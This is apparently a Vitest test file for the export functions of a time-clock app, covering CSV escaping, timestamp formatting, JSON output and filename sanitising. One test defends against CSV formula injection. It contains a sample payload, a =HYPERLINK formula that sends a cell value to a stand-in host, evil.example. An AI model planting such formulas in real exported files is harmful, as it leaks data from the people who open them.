import { afterEach, describe, expect, it, vi } from 'vitest';
import { CSV_HEADERS, csvCell, exportFilename, punchesToCsv, punchesToJson } from '../../src/core/export';
import { makePunch } from './_data-layer-helpers';

/** 最小可用的 RFC 4180 解析器：用來證明輸出的 CSV 能被正確讀回 */
function parseCsv(text: string): string[][] {
  const rows: string[][] = [];
  let row: string[] = [];
  let cell = '';
  let inQuotes = false;
  for (let i = 0; i < text.length; i++) {
    const c = text[i];
    if (inQuotes) {
      if (c === '"') {
        if (text[i + 1] === '"') {
          cell += '"';
          i++;
        } else inQuotes = false;
      } else cell += c;
    } else if (c === '"') inQuotes = true;
    else if (c === ',') {
      row.push(cell);
      cell = '';
    } else if (c === '\r' && text[i + 1] === '\n') {
      row.push(cell);
      rows.push(row);
      row = [];
      cell = '';
      i++;
    } else cell += c;
  }
  if (cell !== '' || row.length > 0) {
    row.push(cell);
    rows.push(row);
  }
  return rows;
}

const ts = new Date(2026, 11, 3, 9, 5, 7).getTime();

describe('punchesToCsv', () => {
  it('標題列與欄位順序：打卡時間,員工,代稱,類型,來源,相似度,紀錄ID,裝置,是否模擬', () => {
    const csv = punchesToCsv([]);
    expect(CSV_HEADERS.join(',')).toBe('打卡時間,員工,代稱,類型,來源,相似度,紀錄ID,裝置,是否模擬');
    expect(csv).toBe('打卡時間,員工,代稱,類型,來源,相似度,紀錄ID,裝置,是否模擬\r\n');
  });

  it('每筆紀錄一列：時間 YYYY/MM/DD HH:mm:ss、上班/下班、人臉/指紋、是/否', () => {
    const csv = punchesToCsv([
      makePunch({ id: 'id-1', ts, employeeName: '王阿明', employeeAlias: '阿明', type: 'in', source: 'face', score: 0.93, deviceId: 'dev-a1b2', simulated: false }),
      makePunch({ id: 'id-2', ts: ts + 3_600_000, employeeName: 'Samantha 示範', employeeAlias: undefined, type: 'out', source: 'finger', score: 1, deviceId: 'dev-a1b2', simulated: true })
    ]);
    const rows = parseCsv(csv);
    expect(rows).toHaveLength(3);
    expect(rows[1]).toEqual(['2026/12/03 09:05:07', '王阿明', '阿明', '上班', '人臉', '0.930', 'id-1', 'dev-a1b2', '否']);
    expect(rows[2]).toEqual(['2026/12/03 10:05:07', 'Samantha 示範', '', '下班', '指紋', '1.000', 'id-2', 'dev-a1b2', '是']);
    // 列以 CRLF 分隔、以 CRLF 結尾（RFC 4180）
    expect(csv.endsWith('\r\n')).toBe(true);
    expect(csv.split('\r\n')).toHaveLength(4);
  });

  it('時間補零（個位數月日時分秒）', () => {
    const t = new Date(2027, 0, 2, 3, 4, 5).getTime();
    expect(parseCsv(punchesToCsv([makePunch({ ts: t })]))[1][0]).toBe('2027/01/02 03:04:05');
  });

  it('不含 BOM（BOM 由 downloadText 負責加）', () => {
    const csv = punchesToCsv([makePunch({ employeeName: '王阿明' })]);
    expect(csv.charCodeAt(0)).not.toBe(0xfeff);
    expect(csv.includes('﻿')).toBe(false);
    expect(punchesToCsv([]).charCodeAt(0)).not.toBe(0xfeff);
  });

  it('RFC 4180 跳脫：逗號、雙引號、換行；讀回內容與原始相同', () => {
    const nasty = ['a,b', 'say "hi"', 'line1\nline2', 'cr\r\nlf', '"quoted"', ',', '""', '中文,「引號」'];
    const rows = parseCsv(punchesToCsv(nasty.map((n, i) => makePunch({ id: `id-${i}`, employeeName: n, employeeAlias: n }))));
    expect(rows).toHaveLength(nasty.length + 1);
    nasty.forEach((n, i) => {
      expect(rows[i + 1][1]).toBe(n);
      expect(rows[i + 1][2]).toBe(n);
      expect(rows[i + 1]).toHaveLength(9); // 欄位數不會被內容打亂
      expect(rows[i + 1][6]).toBe(`id-${i}`);
    });
    expect(csvCell('a,b')).toBe('"a,b"');
    expect(csvCell('say "hi"')).toBe('"say ""hi"""');
    expect(csvCell('plain')).toBe('plain');
  });

  it('CSV 公式注入防護：以 = + - @ Tab CR 開頭的儲存格前綴單引號', () => {
    for (const lead of ['=', '+', '-', '@', '\t', '\r']) {
      const payload = `${lead}SUM(1+1)`;
      const rows = parseCsv(punchesToCsv([makePunch({ employeeName: payload, employeeAlias: payload, deviceId: payload })]));
      expect(rows[1][1], JSON.stringify(lead)).toBe(`'${payload}`);
      expect(rows[1][2]).toBe(`'${payload}`);
      expect(rows[1][7]).toBe(`'${payload}`);
    }
    // 典型攻擊字串，且含逗號與引號（同時需要跳脫）
    const evil = '=HYPERLINK("http://evil.example/?x="&A1,"click")';
    const rows = parseCsv(punchesToCsv([makePunch({ employeeName: evil })]));
    expect(rows[1][1]).toBe(`'${evil}`);
    expect(rows[1][1].startsWith('=')).toBe(false);
    expect(rows[1]).toHaveLength(9);
  });

  it('只防「開頭」：中間出現的 = + - @ 不動；一般中文、英文、含連字號的名字正常', () => {
    const names = ['A=B', 'a+b', 'Mary-Ann', 'x@y.com', '王阿明', "O'Brien", ' =leading space'];
    const rows = parseCsv(punchesToCsv(names.map((n) => makePunch({ employeeName: n }))));
    names.forEach((n, i) => expect(rows[i + 1][1]).toBe(n));
  });

  it('紀錄 ID 與裝置也一併防護；欄位數固定 9', () => {
    const rows = parseCsv(punchesToCsv([makePunch({ id: '-weird-id', deviceId: '@dev' })]));
    expect(rows[1][6]).toBe("'-weird-id");
    expect(rows[1][7]).toBe("'@dev");
    expect(rows[1]).toHaveLength(9);
  });

  it('分數不是有限數字時輸出空白而不是 NaN', () => {
    expect(parseCsv(punchesToCsv([makePunch({ score: Number.NaN })]))[1][5]).toBe('');
  });

  it('大量資料不出錯且列數正確', () => {
    const many = Array.from({ length: 2000 }, (_, i) => makePunch({ id: `m${i}`, employeeName: `員工${i}` }));
    expect(parseCsv(punchesToCsv(many))).toHaveLength(2001);
  });
});

describe('punchesToJson', () => {
  it('輸出完整紀錄的 JSON 陣列（2 空白縮排），可無損讀回', () => {
    const rs = [makePunch({ id: 'a', score: 0.5 }), makePunch({ id: 'b', employeeName: '含"引號"\n換行', simulated: true })];
    const json = punchesToJson(rs);
    expect(JSON.parse(json)).toEqual(rs);
    expect(json).toContain('\n  {');
    expect(json.charCodeAt(0)).not.toBe(0xfeff);
  });
  it('空陣列', () => {
    expect(punchesToJson([])).toBe('[]');
  });
});

describe('exportFilename', () => {
  it('格式：faceclock-<prefix>-YYYYMMDD-HHmmss.<ext>（本地時間）', () => {
    const t = new Date(2026, 11, 3, 10, 15, 0).getTime();
    expect(exportFilename('records', 'csv', t)).toBe('faceclock-records-20261203-101500.csv');
    expect(exportFilename('backup', 'json', t)).toBe('faceclock-backup-20261203-101500.json');
    expect(exportFilename('x', 'csv', new Date(2027, 0, 2, 3, 4, 5).getTime())).toBe('faceclock-x-20270102-030405.csv');
  });

  it('prefix 不合法字元被淨化；空白 prefix 退回 export', () => {
    const t = new Date(2026, 11, 3, 10, 15, 0).getTime();
    expect(exportFilename('a/b\\c:d*e?f', 'csv', t)).toBe('faceclock-a-b-c-d-e-f-20261203-101500.csv');
    expect(exportFilename('my records', 'json', t)).toBe('faceclock-my-records-20261203-101500.json');
    expect(exportFilename('  ', 'csv', t)).toBe('faceclock-export-20261203-101500.csv');
    expect(exportFilename('///', 'csv', t)).toBe('faceclock-export-20261203-101500.csv');
  });

  describe('預設使用目前時間', () => {
    afterEach(() => {
      vi.useRealTimers();
    });
    it('未傳 now 時取 Date.now()', () => {
      vi.useFakeTimers();
      vi.setSystemTime(new Date(2030, 5, 7, 8, 9, 10));
      expect(exportFilename('records', 'csv')).toBe('faceclock-records-20300607-080910.csv');
    });
  });
});
